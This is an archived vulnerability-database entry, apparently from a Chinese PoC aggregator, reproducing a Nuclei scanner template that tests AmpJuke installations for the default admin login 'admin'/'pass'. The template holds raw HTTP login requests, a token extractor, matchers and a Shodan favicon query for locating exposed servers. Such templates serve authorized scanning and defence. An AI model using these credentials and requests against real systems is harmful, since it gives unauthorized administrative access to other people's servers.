---
title: 'ampjuke-default-login: AmpJuke - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AmpJuke
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ampjuke-default-login.yaml
biupoc_url: https://poc.biu.life/ti/TXCTEkA-2JKgefh827JHAKkSOXbpb-8Uzo1HdrXy8jrKzrItcFPjHAC4znZyDMpYKq1Mwfg2MTgHlyYkQo4
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ampjuke-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ampjuke-default-login.yaml
- https://cdn2.qualys.com/docs/qualys-vm-scanning-default-credentials.pdf
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.8.8
- https://cirt.net/passwords/
- https://accesschecker.net/en/device/ampjuke-base-model/port-forwarding
- https://many-passwords.github.io/
- https://accesschecker.net/id/brand/ampjuke
---

# ampjuke-default-login: AmpJuke - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TXCTEkA-2JKgefh827JHAKkSOXbpb-8Uzo1HdrXy8jrKzrItcFPjHAC4znZyDMpYKq1Mwfg2MTgHlyYkQo4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AmpJuke
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AmpJuke contains a default login vulnerability. Default admin login password 'pass' was found.

## PoC

```yaml
id: ampjuke-default-login

info:
  name: AmpJuke - Default Login
  author: ritikchaddha
  severity: high
  description: |
    AmpJuke contains a default login vulnerability. Default admin login password 'pass' was found.
  metadata:
    max-request: 3
    shodan-query: "http.favicon.hash:-121681558"
  tags: default-login,ampjuke,vuln

http:
  - raw:
      - |
        GET /login.php HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /loginvalidate.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        uuid={{url_encode(token)}}&login={{username}}&password={{password}}&Submit=Submit

      - |
        GET /index.php?what=welcome HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - pass

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - 'AmpJuke'
          - 'Track'
          - 'Logout'
          - 'Random play'
        condition: and
        case-insensitive: true

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body_1
        name: token
        group: 1
        regex:
          - 'name="uuid" value="([./a-z0-9-]+)">'
        internal: true
# digest: 4a0a004730450220192793481d66e9b4e93267371db4f3f5be275c31f6716eeae307dff942783168022100b5a454179aa6b76122cc2600453c2d72ef0dc743526f8303411d97f082362f06:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ampjuke-default-login-ampjuke-default-login.yaml`](../../pocs/2025/2025_ampjuke-default-login-ampjuke-default-login.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ampjuke-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ampjuke-default-login.yaml
- https://cdn2.qualys.com/docs/qualys-vm-scanning-default-credentials.pdf
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.8.8
- https://cirt.net/passwords/
- https://accesschecker.net/en/device/ampjuke-base-model/port-forwarding
- https://many-passwords.github.io/
- https://accesschecker.net/id/brand/ampjuke
